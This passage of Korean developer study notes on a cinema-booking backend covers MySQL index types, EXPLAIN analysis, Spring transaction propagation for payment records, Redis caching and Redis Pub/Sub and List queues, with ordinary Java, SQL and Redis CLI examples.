AND  → 1 0 0 1 0 0 1 0   → 1, 4, 7번 행
```

CPU가 비트 연산을 매우 빠르게 처리하고, 0과 1이 반복되는 패턴은 압축이 잘 되어 저장 공간도 작다.

그래서 **값의 종류가 적은 (카디널리티가 낮은) 컬럼**에 강하다. 성별, 상태, 등급, 지역

**단점**

쓰기에 매우 약한다. 행 하나를 바꾸면 관련 비트맵 조각을 수정해야 하는데, DB가 이 조각 단위로 락을 걸기 때문에 여러 행이 동시에 잠긴다.

그래서 데이터를 한 번에 적재하고 주로 읽기만 하는 데이터 웨어하우스에서 쓴다.

## b. 커버링 인덱스

쿼리에 필요한 모든 컬럼이 인덱스 안에 들어 있어서, 테이블(InnoDB에서는 클러스터드 인덱스)을 다시 읽지 않고 인덱스만으로 결과를 만드는 것.

인덱스의 종류가 따로 있는 게 아니라, 인덱스와 쿼리의 관계를 부르는 이름이다.

여기서 “필요한 컬럼”은 SELECT 절만이 아니라, `WHERE, ORDER BY, GROUP BY, JOIN`에 쓰인 컬럼 전부를 말한다.

**왜 빠른가: 테이블 재방문 제거**

앞서 본 세컨더리 인덱스 조회는 두 단계였다.

```sql
CREATE INDEX idx_reservation_member ON reservation (member_id);

SELECT member_id, status, total_amount FROM reservation WHERE member_id = 12;
```

1. 세컨더리 인덱스: `member_id=12`인 리프를 찾아 PK 목록 획득
2. 클러스터드 인덱스: PK마다 트리를 다시 타고 내려가 `status`, `total_amount` 읽기

결과가 1,000건이면 2단계를 1,000번 한다.

인덱스를 다음과 같이 바꾸면 2단계가 사라진다.

```sql
CREATE INDEX idx_reservation_member_status_amount
    ON reservation (member_id, status, total_amount);
```

1. 세컨더리 인덱스: `member_id=12`구간을 읽으면 `status, total_amount`도 리프에 이미 있음 → 끝

쿼리가 쓰는 컬럼 3개가 인덱스에 다 있으니 커버링이다.

그래서 “커버링 인덱스를 만든다”는 말은 실무에서 보통 **”쿼리가 쓰는 컬럼을 전부 담은 복합 인덱스를 만든다”**는 뜻으로 쓰인다.

# 3. 쿼리 실행과 성능 분석

## 쿼리 실행 과정

!image.png

```sql
Client -> Parsor -> Preprocessor -> Optimizer -> Executor -> Storage Engine
```

### 1. Parsing 단계

- SQL Parser가 SQL문을 잘게 쪼개 MySQL 서버가 이해할 수 있는 수준으로 분리한다. (`parse tree 생성`)

### 2. Optimization 단계

- SQL 옵티마이저가 파스트리를 확인하며 쿼리 최적화 및 `실행 계획 수립`

### 3. Execution 단계

- Optimizer가 만든 실행 계획에 따라 Storage Engine에서 실제 데이터 읽기

## 실행 계획 분석

실행 계획이란 옵티마이저가 결정한 최적의 쿼리 실행 방법이다.

```sql
# 실행 계획 조회하기
EXPLAIN [SQL문]

# 실행 계획에 대한 자세한 정보 조회하기
EXPLAIN ANALYZE [SQL문]
```

!image.png

- **id**: SELECT 식별자
- **select_type**: SQL문을 구성하는 SELECT 문의 유형을 출력하는 항목
- **key**: 어떤 인덱스를 사용하는지
- **ref**: 인덱스에서 찾을 값의 출처
- **rows**: MySQL이 스캔하는 예상 행 수

  → EXPLAIN은 MySQL 통계 정보를 가지고 예측한 값 (실제 SQL 문을 실행한 뒤의 실행 계획 X)

- **filtered**: SQL문을 통해 MySQL 엔진이 스토리지 엔진으로부터 가져온 데이터가 필터 조건에 따라 통과한 비율 (필터 조건: WHERE 구의 검색 조건)
- **type**
    - `ALL(Full Table Scan)`: 인덱스 활용 X, 테이블을 처음부터 끝까지 전부 탐색
    - `INDEX(Index Full Scan)`: 인덱스 테이블을 처음부터 끝까지 전부 탐색
    - `RANGE(Index Range Scan)`: 인덱스의 일부 구간만 탐색
    - `REF`: 인덱스를 통해 일부 데이터만 탐색
    - `CONST`: 유니크 인덱스나 PK를 사용해서 1건의 데이터만 찾음

</details>

<details>
<summary>트랜잭션 분리하기 & 캐시·인덱스·쿼리 개선하기</summary>

## 트랜잭션 개선하기

트랜잭션을 분리하는 이유는 크게 두 가지이다.

| 이유 | 예시 | 흔히 쓰는 방법 |
| --- | --- | --- |
|   1. 본 작업이 실패해도 기록을 남기려고 | 결제 시도, 감사 로그, 실패 이력 | `REQUIRES_NEW` |
| 2. 부가 작업의 실패가 본 작업을 망치지 않게 | 주문 후 알림, 포인트 적립 | `REQUIRES_NEW` + catch |

현재 나의 문제 상황은, 본 작업(`결제 승인`)이 실패해도 기록(`결제 시도 기록`)을 남기려는 것이다. catch 필요가 없는 이유는 **결제 시도를 기록하지 못하면 결제 승인도 진행하면 안되기 때문이다.** → 그렇다면 트랜잭션 분리라고는 어려울듯…

2번째 경우는, 부가 작업(`알림`)이 실패해도 본 작업(`주문`)은 커밋시키기 위해서 `REQUIRES_NEW`와 주문 서비스에서 catch를 통해 주문은 무조건 커밋시키기 위해서이다.

### 문제 상황

`confirm()` 전체가 한 트랜잭션이라,

1. 예매, 좌석 INSERT
2. 토스 승인 성공 → 돈이 빠짐
3. 로컬 처리 예외 또는 응답 타임아웃
4. 전체 롤백 → 예매와 paymentKey가 사라지고 Payment는 READY

가 되는 상황이 발생했다. DB에는 `READY`만 남게 되어 결제창 이탈,  승인 거절, 실제 승인 건을 구분할 수 없게되었다.

```java
/***
 * 함수 기능: 좌석을 확정하여 예매를 생성하고 토스에 결제 승인을 요청한다.
 * @param paymentKey 토스가 발급한 결제 키
 * @param orderId 서버가 생성한 주문 번호
 * @param amount 토스가 리다이렉트 파라미터로 보낸 금액 (대조용으로만 쓴다)
 * @return PaymentConfirmResponse 예매 ID, 주문 정보, 확정된 좌석
 */
@Transactional
public PaymentConfirmResponse confirm(String paymentKey, String orderId, Integer amount) {

    Payment payment = paymentRepository.findByOrderId(orderId)
            .orElseThrow(() -> new PaymentException(PaymentErrorCode.PAYMENT_ORDER_NOT_FOUND));

    // 결제 요청 응답으로 전달받은 amount와 DB에 저장한 금액과 대조한다.
    if (!payment.getTotalAmount().equals(amount)) {
        log.warn("[결제 금액 불일치] orderId={}, 저장된 금액={}, 전달된 금액={}",
                orderId, payment.getTotalAmount(), amount);
        throw new PaymentException(PaymentErrorCode.PAYMENT_AMOUNT_MISMATCH);
    }

    List<PaymentSeat> paymentSeats = paymentSeatRepository.findAllByPaymentId(payment.getId());

    // 좌석 예매를 확정하여 DB에 저장한다.
    Reservation reservation = reservationService.reserve(
            payment.getMember(),
            payment.getScreening(),
            payment.getTotalAmount(),
            toSeatCommands(paymentSeats));

    payment.linkReservation(reservation);

    // 좌석을 확보한 뒤 토스에 결제 승인 요청을 보낸다.
    TossPaymentConfirmResponse result =
            tossPaymentClient.confirm(paymentKey, orderId, payment.getTotalAmount());
            
		...
```

### 해결

`REQUIRES_NEW`를 통해, 승인 기록이 별도 트랜잭션에서 먼저 커밋되게 하고, 바깥이 롤백되어도 남게한다.

이제 `Payment`가 `READY`인데 시도가 `APPROVED`면 복구 및 환불 대상이고, 오래된 `REQUESTED`면 토스 조회 대상으로 골라낼 수 있게 된다.

```java
/***
 * 함수 기능: 토스에 승인을 보내기 전에 승인 시도를 별도 트랜잭션으로 기록한다.
 *          FK 검사가 payment 행의 공유 락을 요구하므로, 바깥 트랜잭션이 payment를
 *          변경(flush)하기 전에 호출해야 한다. 아니면 자기 자신의 락을 기다리게 된다.
 * @param paymentId 승인할 결제 식별자
 * @param paymentKey 토스가 발급한 결제 키
 * @param amount 승인을 요청할 금액
 * @return 승인 시도 식별자
 */
@Transactional(propagation = Propagation.REQUIRES_NEW)
public Long record(Long paymentId, String paymentKey, Integer amount) {

    // 바깥 트랜잭션의 엔티티를 공유하지 않도록, FK만 연결하는 참조를 새로 만든다.
    PaymentConfirm confirm = paymentConfirmRepository.save(PaymentConfirm.builder()
            .payment(paymentRepository.getReferenceById(paymentId))
            .paymentKey(paymentKey)
            .amount(amount)
            .build());

    log.info("[결제 승인 시도] paymentId={}, confirmId={}, amount={}",
            paymentId, confirm.getId(), amount);

    return confirm.getId();
}    /***
     * 함수 기능: 토스에 승인을 보내기 전에 승인 시도를 별도 트랜잭션으로 기록한다.
     *          FK 검사가 payment 행의 공유 락을 요구하므로, 바깥 트랜잭션이 payment를
     *          변경(flush)하기 전에 호출해야 한다. 아니면 자기 자신의 락을 기다리게 된다.
     * @param paymentId 승인할 결제 식별자
     * @param paymentKey 토스가 발급한 결제 키
     * @param amount 승인을 요청할 금액
     * @return 승인 시도 식별자
     */
    @Transactional(propagation = Propagation.REQUIRES_NEW)
    public Long record(Long paymentId, String paymentKey, Integer amount) {

        // 바깥 트랜잭션의 엔티티를 공유하지 않도록, FK만 연결하는 참조를 새로 만든다.
        PaymentConfirm confirm = paymentConfirmRepository.save(PaymentConfirm.builder()
                .payment(paymentRepository.getReferenceById(paymentId))
                .paymentKey(paymentKey)
                .amount(amount)
                .build());

        log.info("[결제 승인 시도] paymentId={}, confirmId={}, amount={}",
                paymentId, confirm.getId(), amount);

        return confirm.getId();
    }
```

## 성능 최적화

1. **사용한 캐시 전략**
    - 읽기 전략: Cache-Aside이다. 캐시 조회 → 없으면 DB 조회 → 캐시 저장.

      변경은 드물고, 같은 목록을 반복해서 읽고, 캐시에 문제가 생겨도 DB로 조회할 수 있다.

    - 쓰기 전략: Write-Around + 캐시 무효화

      영화관 하나가 바뀔 때 전체 목록을 다시 만들어 저장하는 것보다, 지우고 다음 조회에서 채우는 편이 단순하다.

2. **캐싱한 데이터와 해당 데이터를 선택한 이유**

   캐시에는 자주 읽히고, 잘 바뀌지 않으며, 잠시 이전 값이 보여도 괜찮은 데이터를 주로 저장한다.

   그래서 전체 영화관 목록을 캐시했다. 모든 사용자에게 결과가 같고, 관리자만 변경하며, 매번 전체 조회가 발생하기 때문이다.

3. **캐시 키와 만료 시간**
    - 키: `cinemal::all`. 조건 없는 목록 하나라 고정했다.
    - TTL: 10분. 무효화에 실패했을 때 오래된 값이 남는 시간을 제한한다.
4. **데이터가 변경되면 무효화하는 방법**

   등록, 수정, 삭제의 커밋이 성공한 뒤 키를 삭제하고, 다음 조회에서 다시 채운다.

5. **일시적으로 오래된 데이터가 조회되어도 괜찮은가?**

   이름과 주소는 잠시 늦게 보여도 허용할 수 있다. 조회와 변경이 겹치거나 무효화가 실패하면 저장된 시점부터 최대 10분간 이전 값이 보일 수 있다.


### 1. 캐싱 적용하기

**CacheConfig** (캐시 설정)

```java
/***
 * 캐시 프록시가 트랜잭션 프록시를 감싸도록 순서를 앞당긴다.
 * 히트 시 트랜잭션(DB 커넥션)을 열지 않고, 무효화는 커밋이 끝난 뒤에 일어난다.
 */
@Configuration
@EnableCaching(order = Ordered.LOWEST_PRECEDENCE - 1)
public class CacheConfig implements CachingConfigurer {

    public static final String CINEMAS = "cinemas";

    // 무효화에 실패하거나 조회와 변경이 겹쳐 옛 값이 저장돼도, 이 시간이 지나면 갱신된다.
    private static final Duration CINEMAS_TTL = Duration.ofMinutes(10);

    @Bean
    public RedisCacheManager cacheManager(RedisConnectionFactory connectionFactory) {

        // 커넥션 팩토리에 따라 쓰기/삭제가 비동기로 동작할 수 있어, 완료를 기다리고 실패를 감지하게 한다.
        RedisCacheWriter cacheWriter = RedisCacheWriter.create(
                connectionFactory, RedisCacheWriter.RedisCacheWriterConfigurer::immediateWrites);

        return RedisCacheManager.builder(cacheWriter)
                .withCacheConfiguration(CINEMAS, cinemasConfiguration())
                .disableCreateOnMissingCache() // TTL과 타입을 정하지 않은 캐시는 만들지 않는다.
                .build();
    }
  
    private RedisCacheConfiguration cinemasConfiguration() {

    JsonMapper mapper = JsonMapper.builder().build();
    JavaType type = mapper.getTypeFactory().constructCollectionType(List.class, CinemaResponse.class);

    return RedisCacheConfiguration.defaultCacheConfig()
            .entryTtl(CINEMAS_TTL)
            .disableCachingNullValues()
            .serializeValuesWith(SerializationPair.fromSerializer(
                    new JacksonJsonRedisSerializer<List<CinemaResponse>>(mapper, type)));
}
```

- `@EnableCaching`을 통해 `@Cacheable`과 `@CacheEvict`를 동작하게 한다. `order`는 값이 작을수록 바깥쪽이므로, 캐시가 트랜잭션을 감싼다.

  캐시 프록시 → 트랜잭션 프록시 → CinemaService

- `cacheManager()`를 통해 Redis를 캐시 저장소로 연결한다.
    - `immediateWrites()` - 저장•삭제가 끝날 때까지 기다린다. 비동기라면 삭제 전에 응답이 나가거나 실패를 놓칠 수 있기 때문에.
    - `withCacheConfiguration(...)` - `cinemas` 캐시에 전용 설정을 적용한다.
- `cinemasConfiguration()`을 통해 저장 형식을 정한다.

**[조회 - 히트] 캐시 확인 → 반환**

**[조회 - 미스] 캐시 확인 → TX 시작 → DB 조회 → TX 종료 → 캐시 저장 → 반환**

```java
요청 흐름

사용자 요청
  ↓
필터 (JWT 검증, AT가 있으면 블랙리스트 조회)
  ↓
CinemaController.findAllCinema()          ← 항상 실행
  ↓ cinemaService.findAllCinema() 호출
캐시 프록시: Redis에서 cinemas::all 조회   ← 여기서 갈림
  ├─ 있음 → 컨트롤러로 바로 반환
  └─ 없음 → 트랜잭션 시작 → 서비스 본문 → DB 조회 → 트랜잭션 종료
            → 캐시에 저장 → 컨트롤러로 반환
  ↓
컨트롤러가 ApiResponse로 감싸 응답        ← 항상 실행
```

```java
/***
 * 함수 기능: 전체 영화관 목록을 조회합니다.
 * @return List<CinemaResponse> 모든 영화관 ID, 지역, 주소
 */
@Cacheable(cacheNames = CacheConfig.CINEMAS, key = "all")
public List<CinemaResponse> findAllCinema() {

    return cinemaRepository.findAll().stream()
            .map(CinemaResponse::from)
            .toList();
}
```

- `findAllCinema()`가 호출되면 본문이 실행되기 전에 프록시가 먼저 Redis를 조회한다.

  캐시 프록시가 Redis에서 `cinemas::all`로 조회하는데,

  데이터가 있다면, JSON을 List<CinemaResponse>로 변환해 반환

  데이터가 없다면, 본문 실행(DB 조회) → JSON으로 저장 (TTL 10분) → 반환


**[변경 - 성공] TX 시작 → DB 변경 → 커밋 → 캐시 삭제**

**[변경 - 실패] TX 시작 → 예외 → 롤백 (캐시 유지)**

```java
요청 흐름 (수정 예시)

관리자: PUT /api/v1/cinemas/1
  ↓
필터 (JWT 검증, 블랙리스트 조회)
  ↓
요청 값 검증(@Valid), ADMIN 권한 확인(@PreAuthorize)   ← 실패하면 여기서 종료
  ↓
CinemaController.updateCinema()
  ↓ cinemaService.updateCinema() 호출
① 캐시 프록시: 아직 삭제하지 않고 다음으로 진행
  ↓
② 트랜잭션 프록시: 트랜잭션 시작
  ↓
③ 서비스 본문: 영화관 조회 → 중복 검사 → 엔티티 변경 → DTO 생성
  ↓
④ 트랜잭션 프록시: UPDATE 실행 → 커밋
  ↓
⑤ 캐시 프록시: DEL cinemas::all                        ← 커밋 성공 후
  ↓
컨트롤러가 ApiResponse로 감싸 응답
```

```java
/***
 * 함수 기능: 해당 영화관 정보를 업데이트한다.
 * @param cinemaId 영화관 ID
 * @param request 변경할 영화관 정보 (지역, 주소)
 * @return CinemaResponse 변경된 영화관의 ID, 지역, 주소
 */
@Transactional
@CacheEvict(cacheNames = CacheConfig.CINEMAS, key = "all")
public CinemaResponse updateCinema(Long cinemaId, CinemaUpdateRequest request) {

    Cinema cinema = findCinemaById(cinemaId);

    // 자신 제외 같은 지역과 주소가 존재하는지 검사한다.
    if (cinemaRepository.existsByRegionAndAddressAndIdNot(request.region(), request.address(), cinemaId)) {
        throw new CinemaException(CinemaErrorCode.CINEMA_ALREADY_EXISTS);
    }

    cinema.update(request.name(), request.region(), request.address());

    return CinemaResponse.from(cinema);
}
```

- `@CacheEvict`: 메서드가 실행될 때 캐시에 저장된 값을 삭제하는 어노테이션.

### 2. 인덱스 적용하기

#### 문제

먼저 실험을 위해 `Payment` 테이블에 데이터 100만개를 추가했다.

그리고 나서 특정 `Payment`의 `order_id(주문번호)`를 조회하는 쿼리(`EXPLAIN ANALYZE`)를 날려보았더니 결과가 다음과 같았다.

```sql
explain analyze select * from payment
where order_id = 'cgv_50d12cb5';
```

```java
-> Filter: (payment.order_id = 'cgv_50d12cb5')  (cost=108348 rows=98678) (actual time=0.261..3227 rows=1 loops=1)     
    -> Table scan on payment  (cost=108348 rows=986777) (actual time=0.242..2888 rows=1e+6 loops=1) 
```

**읽는 순서**

`EXPLAIN ANALYZE`는 들여쓰기가 깊은 쪽(아래)이 먼저 실행되고, 결과를 위로 넘겨준다.

→ 1. Table scan on payment  = 테이블 전체를 처음부터 끝까지 읽기

→ 2. Filter: (payment.order_id = ‘cgv_50d…’) = 넘겨받은 행마다 조건 비교

괄호 두 개 중 앞은 `옵티마이저의 예상`, 뒤는 `실제 실행 결과`이다.

| 항목 | 의미 |
| --- | --- |
| `cost`  | 옵티마이저가 계산한 상대 비용(시간 단위 아님) |
| `rows`(앞 괄호) | 예상 행 수 |
| `actual time=A...B` | A: 첫 행을 내놓기까지 걸린 시간(ms), 
B: 모든 행을 내놓기까지 걸린 시간(ms) |
| `rows`(뒤 괄호) | 실제로 처리한 행수 |
| `loops` | 이 단계가 반복 실행된 횟수 |

**Table scan on payment**

- 인덱스 없이 테이블 전체를 스캔했다. → 클러스터드 인덱스 리프(`pk`)를 처음부터 끝까지 순회하였다.
- 예상 약 98만건, 실제 `100만 건`을 읽었다.
- 마지막 행까지 읽는 데 약 2.9초가 걸렸다.

**Filter**

- 읽은 100만 건 각각에 `order_id = 'cgv_50d...`를 비교해서 1건만 통과했다.
- 전체 약 3.2초. 스캔 2.9초에 100만 번의 비교 비용이 더해진 값이다.

→ 결국 주문번호를 조회하는데 총 3초라는 시간이 걸리게 된다. 이를 줄이기 위해 `order_id`로 유니크 인덱스(`세컨더리 인덱스`)를 만든다.

일반 세컨더리 인덱스와 다른 점은, 그 구조가 같지만 유니크라서 1건 찾으면 바로 종료 (`type: const`)된다. 일반 세컨더리 인덱스는 같은 값이 더 있을 수 있어 다음 값까지 확인한다.

#### 해결

```sql
1. 유니크 인덱스(order_id) 탐색 -> id = 12획득 (payment의 pk)
2. 클러스터드 인덱스 탐색 -> id = 12 행 전체 읽기
```

**유니크 인덱스 생성하기**

```sql
create index payment_order_id_uindex
on payment (order_id);
```

**인덱스 생성 후 실행결과**

!EXPLAIN → ref=const

EXPLAIN → ref=const

!EXPLAIN ANALYZE

EXPLAIN ANALYZE

- Rows fetched before execution: “실행 전에 이미 가져왔다”

  유니크 인덱스에 상수로 일치하는 조건이면, 결과가 최대 1건임이 확실하다. 그래서 MySQL은 이 행을 실행 단계까지 기다리지 않고 `쿼리 최적화 단계에서 바로 읽어 버린다`

  이것이 `EXPLAIN`의 `type:const` 접근 방식이다.


→ 약 3.2초에서 1ms미안으로 줄일 수 있었다.

**결론적으로 풀 스캔이 사라지고 유니크 인덱스로 1건만 읽는 구조가 되었다.**

### 3. 쿼리 최적화하기

#### 문제

**PaymentService.validateSeatsNotReserved()**

```java
/***
 * 함수 기능: 이미 점유된(RESERVED) 좌석이 포함되어 있는지 검사한다.
 *          점유가 풀린(UNRESERVED) 좌석은 다시 판매할 수 있으므로 통과시킨다.
 * @param seats 요청한 좌석 좌표 목록
 * @param screeningId 상영회차 식별자
 */
private void validateSeatsNotReserved(List<SeatPosition> seats, Long screeningId) {

    // 해당 상영 회차에서 점유 중인 좌석만 Set에 담는다.
    Set<SeatPosition> reserved = reservationSeatRepository.findAllByScreeningId(screeningId).stream()
            .filter(ReservationSeat::isReserved)
            .map(seat -> new SeatPosition(seat.getSeatRow(), seat.getSeatNumber()))
            .collect(Collectors.toSet());

    // 만약, 요청한 좌석 좌표 목록이 reserved 목록에 있다면 -> 예외를 반환한다.
    if (seats.stream().anyMatch(reserved::contains)) {
        throw new PaymentException(PaymentErrorCode.PAYMENT_SEAT_ALREADY_TAKEN);
    }
}
```

결제 요청(`ready`)마다 실행되는 쿼리인데, 알고 싶은 것은 “내가 고른 2석이 팔렸는가?”뿐이다.

하지만 실제로는

- 예매된 모든 좌석을 가져온다.
- 취소된(`UNRESERVED`) 좌석 행도 가져온다.
- 좌표와 상태만 쓰는데 모든 컬럼을 엔티티로 읽게된다.

#### 개선하기

```java
private void validateSeatsNotReserved(List<SeatPosition> seats, Long screeningId){
	
	// 현재 점유 중(active)인 좌석들만 가져온다.
	List<String> seatKeys = seats.stream()
				.map(seat -> ReservationSeat.activeSeatKey(screeningId, seat.seatRow(), seat.seatNumber()))
				.toList();
				
	// 만약 점유 중인 좌석들을 예매하려하면 에러를 발생시킨다.
	if (reservationSeatRepository.existsByActiveSeatKeyIn(seatKeys)){
		throw new PaymentException(PaymentErrorCode.PAYMENT_SEAT_ALREADY_TAKEN);
	}
}
```

실행되는 SQL의 형태는 다음과 같이 바뀐다.

```sql
# 전
SELECT id, age_group, price, ... FROM reservation_seat WHERE screening_id = 1;

# 후
SELECT id FROM reservation_seat WHERE active_seat_key IN ('1:3:5', '1:3:6') LIMIT 1;
```

만약 300석 회차에서 250석이 예매됐고, 취소 이력 100건이 있으며, 2석을 요청한 경우에

|  | 전 | 후 |
| --- | --- | --- |
| DB에서 가져오는 행 | 350행 | 최대 1행 |
| 가져오는 컬럼 | 전체 | id만 |
</details>

## 8주차 비동기 처리
<details>
<summary>Redis</summary>

## 1. `@Async`만으로 부족한 이유

`@Async`를 이용해 비동기로 처리한다면, 다른 스레드에 맡기니 주문 응답은 빨라질 것이다.

하지만 실제 서비스에서는 다음 문제가 생긴다.

- 작업은 서버의 메모리(스레드 풀 대기열)에만 있다. → 서버가 죽으면 사라진다.
- 같은 애플리케이션 안에서만 존재한다. → 다른 서버로 넘길 수 없다.
- 요청을 받은 서버가 처리한다. → 놀고 있는 서버에 나눠줄 수 없다.
- 예외가 로그로 남고 끝난다. → 재시도, DLQ(`Dead Letter Queue`)를 직접 만들어야 한다.
- 메모리 대기열에 계속 쌓이거나, 꽉 차면 작업을 거절한다.

→ 즉, `@Async`는 **일을 다른 스레드에 맡기는 것**이다. 맡긴 일은 그 서버의 메모리 안에만 있다.

## 2. 메시지브로커의 도입

```mermaid
flowchart LR
    O[주문 서버] -- "메시지 맡기기" --> B[(메시지를 맡아주는 곳)]
    B --> N[알림 서버]
    B --> P[포인트 서버]
    B --> C[쿠폰 서버]
```

주문 서버는 “주문이 완료됐다”는 메시지를 서버 밖의 저장소에 맡기고 끝낸다.

받는 쪽은 각자 꺼내어 처리한다.

## 3. Redis Pub/Sub

Publisher가 받는 쪽을 직접 지정하지 않고 채널에 메시지를 발행하면,

그 채널을 구독 중인 모든 Subsciber에게 메시지가 전달되는 메시징 방식

!image.png

- **Publisher**: 채널 이름을 통해 메시지를 보낸다. 누가 받는지는 모른다.
- **Channel**: 메시지가 지나가는 통로. 미리 만들 필요 없이 이름만 정하면 된다.
- **Subscriber**: 채널을 구독하고 있다가 메시지를 받는다.

**특징**

1. 보내는 쪽과 받는 쪽이 서로를 모른다. (주문 서버는 알림 서버의 주소를 몰라도 된다.)
2. 채널을 구독 중인 모든 구독자에게 전달된다. (1:N)
3. Redis는 메시지를 저장하지 않는다. 전달하고 끝이다.

**기본 명령어**

| PUBLISH order.completed “orderId:42” | 메시지 발행. 반환값은 메시지를 받은 구독자 수 |
| --- | --- |
| SUBSCRIBE order.completed | 채널 구독 |
| PSUBSCRIBE order.* | 패턴으로 구독. `order.completed`, `order.canceled`를 모두 받는다. |
| UNSUBSCRIBE / PUBSUBSRIBE | 구독 해제 |

**Redis Pub/Sub은 내부적으로 어떻게 동작할까?**

Redis는 채널을 `Map<channel명, Set<Client>>` 형태로 보관한다.

이 `Client` 객체는 소켓으로 실제 tcp로 연결된 객체들을 추적한다.

!image.png

`SUBSCRIBE` 요청이 오면 채널맵의 집합에 Client 객체를 추가한다. 채널은 미리 만들어 두는 개념이 아니라, 첫 구독자가 생기는 순간 Map에 키가 생긴다.

`UNSUBSCRIBE` 요청이 오면, 채널맵에서 Client 객체를 삭제한다. Set이 비면 채널 키 자체도 Map에서 삭제한다.

구독자가 0명인 채널은 존재하지 않는다. (`PUBSUB CHANNELS`에 안보인다.)

`PUBLISH` 요청이 오면 해당 채널을 구독하고 있는 Client 집합을 순회하며 전파(`버퍼에 쓰기`)한다.

- 구독자가 없으면 메시지가 아무 데도 가지 않고 0을 돌려준다.
- 구독자가 느리면 출력 버퍼에 메시지가 쌓이고, 한도를 넘으면 연결이 끊긴다.

### 실습

**구독 중일 때 발행하기**

```sql
// 구독 (터미널1)
127.0.0.1:6379> SUBSCRIBE order.completed
1) "subscribe"
2) "order.completed"
3) (integer) 1
```

```sql
// 발행 (터미널2)
127.0.0.1:6379> PUBLISH order.completed "orderId:42"
(integer) 1
```

```sql
// 터미널 1에 메시지가 도착한다.
1) "message"
2) "order.completed"
3) "orderId:42"
```

**구독자가 없을 때 발행하기**

```sql
127.0.0.1:6379> PUBLISH order.completed "orderId:43"
(integer) 0
```

- 받은 구독자가 0명이다. (터미널 1에서 다시 접속해서 구독해도 `orderId:43`은 오지 않는다.

**구독자가 2명일 때 발행하기**

```sql
127.0.0.1:6379> PUBLISH order.completed "orderId:44"
(integer) 2
```

- 두 터미널 모두 같은 메시지를 받는다.

### 한계

Redis Pub/Sub은 `at-most-once`(한 번 가거나, 아예 안간다)

주문 완료 → 알림 발송 경우를 생각해볼때,

```mermaid
flowchart LR
    P[주문 서버<br/>Publisher] -- PUBLISH --> C((order.completed<br/>채널))
    C -- 전달 --> S1[알림 서버<br/>Subscriber]
    C -- 전달 --> S2[포인트 서버<br/>Subscriber]
```

1. 알림 서버가 배포 중이라 잠깐 꺼져있었다면?

   → 그동안 들어온 주문의 알림은 영영 안 간다. (`PUBLISH` 결과 `0`이기 때문)

2. 알림 발송 중 예외가 터졌다면?

   → ack가 없어서 같은 메시지를 다시 받을 방법이 없다.

3. 알림 서버를 3대로 늘렸다면?

   → 3대가 모두 받아서 알림이 3번 나간다.

4. 알림 서버가 느려서 메시지가 밀린다면?

   → 버퍼가 한도를 넘으면 Redis가 연결을 끊고, 쌓여 있던 메시지도 사라진다.


### 정리

**사용할 상황 →** 모든 서버가 받아야 하고, 조금 유실되어도 괜찮을 때 쓴다.

ex) 채팅 메시지, 로컬 캐시 무효화 알림

주문 완료 후 알림 발송 → 유실되거나 여러 번 발송될 수 있기에 부적합

결제 완료 후 포인트 적립 → 딱 한 번, 확실하게 처리되어야 하기에 부적합

**→ 결국 Redis Pub/Sub은 메시지 큐가 아니라 방송이다.**

- 틀어놓은 사람만 듣는다.
- 놓치면 끝이다.
- 듣는 사람 모두가 같은 걸 듣는다.

## 4. Redis List

문자열을 넣은 순서대로 저장하는 연결 리스트이다.

양 끝에 넣고 빼는 연산이 O(1)이라 큐로 쓰기 좋다.

| Pub/Sub의 한계 | List에서는? |
| --- | --- |
| 받는 쪽이 없으면 메시지가 사라진다. | 꺼내갈 때까지 리스트에 남아있다. |
| 구독자 모두가 받는다. | 먼저 꺼낸 한 명만 가져간다. |

**구조**

```mermaid
flowchart LR
    P[주문 서버<br/>Producer] -- LPUSH --> Q[(queue:notification<br/>List)]
    Q -- BRPOP --> C1[알림 서버 1<br/>Consumer]
    Q -. BRPOP 대기 .-> C2[알림 서버 2<br/>Consumer]
```

- **Producer**: 리스트의 왼쪽에 메시지를 넣는다. (`LPUSH`)
- **Consumer**: 리스트의 오른쪽에서 메시지를 꺼낸다. (`RPOP`, `BRPOP`)

**핵심 특징**

1. 메시지를 저장한다. → 컨슈머가 없어도 꺼내갈 때까지 남아있다.
2. 한 메시지는 한 명만 가져간다. 서버를 늘리면 일을 나눠서 처리한다. (1:1)
3. 소비자가 직접 꺼내간다. (pull)
4. 꺼내는 순간 리스트에서 사라진다.

**기본 명령어**

| 명령어 | 설명 |
| --- | --- |
| `LPUSH queue:notification "orderId:42"` | 왼쪽에 넣기. 반환값은 넣은 뒤의 리스트 길이 |
| `RPOP queue:notification` | 오른쪽에서 꺼내기. 버이 있으면 nil |
| `BRPOP queue:notification 5` | 꺼내되, 비어 있으면 최대 5초 기다리기. `0`이면 올 때까지 계속 기다린다. |
| `BRPOP queue:high queue:low 5` | 여러 리스트를 왼쪽 키부터 확인한다. 우선순위 큐로 쓸 수 있다. |
| `LRANGE key 0 -1` | 전체 조회 (꺼내지 않고 보기만) |
| `LMOVE src dst RIGHT LEFT` | `src`의 오른쪽에서 꺼내 `dst`의 왼쪽에 넣기.
꺼내기와 넣기가 원자적으로 일어난다. |
- BRPOP을 사용하는 이유

  `RPOP`은 리스트가 비어있으면 바로 `(nil)`을 돌려준다.

  그래서 메시지가 올 때까지 계속 물어봐야 한다. → 폴링

  `BRPOP`은 Redis가 연결을 붙잡고 기다리다가 메시지가 들어오는 즉시 돌려줘서, 쓸데 없는 요청 없이 바로 받을 수 있다.


### 실습

**받는 쪽이 없어도 메시지가 남아 있다**

```mermaid
127.0.0.1:6379> LPUSH queue:notification "orderId:42"
(integer) 1
127.0.0.1:6379> LPUSH queue:notification "orderId:43"
(integer) 2
127.0.0.1:6379> LRANGE queue:notification 0 -1
1) "orderId:43"
2) "orderId:42"
```

Pub/Sub에서는 구독자가 0명이면 메시지가 사라진다.

List는 꺼내갈 사람이 없어도 그대로 남아있다.

**먼저 넣은 것부터 꺼낸다. (FIFO)**

```mermaid
127.0.0.1:6379> RPOP queue:notification
"orderId:42"
127.0.0.1:6379> RPOP queue:notification
"orderId:43"
127.0.0.1:6379> RPOP queue:notification
(nil)
```

**비어 있으면 기다린다. (BRPOP)**

```java
// 터미널1 (소비자): 리스트가 비어 있어서 그대로 멈춰 기다린다.
127.0.0.1:6379> BRPOP queue:notification 0
```

```java
// 터미널2 (생산자): 리스트에 메세지를 넣는다.
127.0.0.1:6379> LPUSH queue:notification "orderId:44"
(integer) 1
```

```java
// 터미널1이 바로 깨어나 메시지를 받는다.
1) "queue:notification" // 어느 리스트에서 꺼냈는지
2) "orderId:44"
(5.32s) // 기다린 시간
```

**소비자가 2명이면 한 명만 받는다.**

```java
// 터미널 1과 터미널 3에서 차례로 BRPOP queue:notification 0을 실행하고,
